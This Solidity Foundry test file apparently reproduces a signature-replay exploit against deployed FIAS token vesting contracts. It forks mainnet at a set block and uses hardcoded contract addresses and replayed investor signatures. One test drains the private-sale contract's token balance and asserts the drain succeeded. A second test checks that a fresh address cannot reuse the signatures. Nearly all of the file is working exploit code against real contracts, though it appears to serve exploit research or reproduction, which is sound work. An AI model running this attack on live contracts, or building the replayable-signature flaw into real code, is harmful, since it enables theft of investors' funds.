// SPDX-License-Identifier: MIT
pragma solidity ^0.8.25;
interface Vm {
    function createSelectFork(string calldata, uint256) external returns (uint256);
    function envOr(string calldata, string calldata) external view returns (string memory);
    function prank(address) external;
}
interface IERC20 { function balanceOf(address) external view returns (uint256); }
interface IFiasVesting {
    struct Signer { address userAddress; address contractAddress; uint256 id; uint256 timestamp; bytes signature; }
    function addInvestorDetails(uint256 amount, Signer memory _signer) external;
    function withdrawTokenfunction(Signer memory _signer) external;
    function addAirdrop(uint256 airdropamount, Signer memory _signer) external;
    function withdrawAirdropfunction(Signer memory _signer) external;
    function getSigner(Signer memory _signer) external view returns (address);
    function usedNonce(address user, uint256 timestamp) external view returns (bool);
    function isUserAdded(address user) external view returns (bool);
}
contract FiasFreshTest {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));
    address constant FIAS = 0x1d64231E179f074BAA3f22d44a6Ca3a2670b2709;
    address constant PRIV = 0x2e76e0B3bb0A71EC913e12a99e5B8CC2F71207Fd;
    address constant SAFT = 0x7A9ECcc3ED80bd0f028044e1fdEA05ee5655A4C8;
    address constant DROP = 0xC2A0dB4d8dd48db343CFe4Ae151AC975F5A08a75;
    address constant ALICE = 0x83A7cb0f21F68Aa0c8ae01EE7D404042F1d06608;
    address constant OTHER1 = 0x6f54C4f9D906c3559F57DB4940B0327e91F56bC1;
    address constant OTHER2 = 0x2d9940f1518AEae86eA66cb64D617f26d09F81A1;
    address constant OTHER3 = 0x742Ae95F13d68Cd6C8E7832573c65C8B7FE1617f;
    address constant BOB = address(0xB0B1);
    event log_named_uint(string key, uint256 val);
    function setUp() public {
        string memory rpc = vm.envOr("ETH_RPC", string("https://ethereum-rpc.publicnode.com"));
        vm.createSelectFork(rpc, 26740698);
    }
    function sigAlicePrivate() internal pure returns (IFiasVesting.Signer memory s) {
        s = IFiasVesting.Signer(ALICE, PRIV, 1, 1718119182408, hex"e51cb01d596e67094d1fad6b6536cbb7eeee2d116e7b3d664e09f24e23e57ed2710e6d0566c2cfe1c66f579819fc4c13a8d7fbd8e185db57dd55051333b06be71c");
    }
    function sigOtherPrivate() internal pure returns (IFiasVesting.Signer memory s) {
        s = IFiasVesting.Signer(OTHER1, PRIV, 1, 1718170134885, hex"6687590552d1e74246639b7d9472efea013c198eeac7e6985c01cc8cb0ae01d7681cd9dbb297eaae695d858d97f914cd90c2e14078842d2e4400520fbeaff55c1b");
    }
    function sigAliceSaft() internal pure returns (IFiasVesting.Signer memory s) {
        s = IFiasVesting.Signer(ALICE, SAFT, 1, 1718120708956, hex"3e6625aec18156535a0cb52499fc8c677092c1c1c9732fee459e2584c3a0965026bf76fe8dceb5fb25cb4681b630eb02cbbb365d53b31e7aa051f16d704857321c");
    }
    function sigOtherSaft() internal pure returns (IFiasVesting.Signer memory s) {
        s = IFiasVesting.Signer(OTHER2, SAFT, 1, 1718120183946, hex"6603707806c4ea251417c5698e2068e3bb91157943ded6fa6feb910b283cef9e7743a23ea44f3b1a490c5bc88bd21e93e4abbe6fbbd0234768cb06785da4cd501c");
    }
    function test_existingInvestorDrainStillWorks() public {
        uint256 b0 = IERC20(FIAS).balanceOf(PRIV);
        require(b0 == 223169185050960000119, "bal");
        uint256 amount = b0 * 100 / 117;
        vm.prank(BOB);
        IFiasVesting(PRIV).addInvestorDetails(amount, sigAlicePrivate());
        vm.prank(ALICE);
        IFiasVesting(PRIV).withdrawTokenfunction(sigOtherPrivate());
        uint256 b1 = IERC20(FIAS).balanceOf(PRIV);
        emit log_named_uint("private_before", b0);
        emit log_named_uint("private_after", b1);
        require(b1 < b0 / 1000, "not drained");
    }
    function test_freshEOBCannotWithdraw() public {
        uint256 b0 = IERC20(FIAS).balanceOf(PRIV);
        require(b0 == 223169185050960000119, "bal");
        uint256 amount = b0 * 100 / 117;
        // Fresh BOB with ALICE's historical signature marks Investors[ALICE], not Investors[BOB]
        vm.prank(BOB);
        IFiasVesting(PRIV).addInvestorDetails(amount, sigAlicePrivate());
        require(IFiasVesting(PRIV).isUserAdded(BOB), "bob marked");
        // BOB's own Investors record is zero -> withdraw reverts
        vm.prank(BOB);
        (bool ok,) = PRIV.call(abi.encodeWithSelector(IFiasVesting.withdrawTokenfunction.selector, sigOtherPrivate()));
        require(!ok, "fresh EOB withdrew");
        // Forged signer userAddress=BOB with ALICE signature fails signer check
        IFiasVesting.Signer memory forged = sigAlicePrivate();
        forged.userAddress = BOB;
        require(IFiasVesting(PRIV).getSigner(forged) != 0xeee499c5691439cd88d0419EC216D1c4bAc942f7, "forged recovered signer");
        // ALICE-controlled address is required; demonstrate ALICE can withdraw (same as exploit)
        emit log_named_uint("fresh_eob_blocked_balance", b0);
    }
}
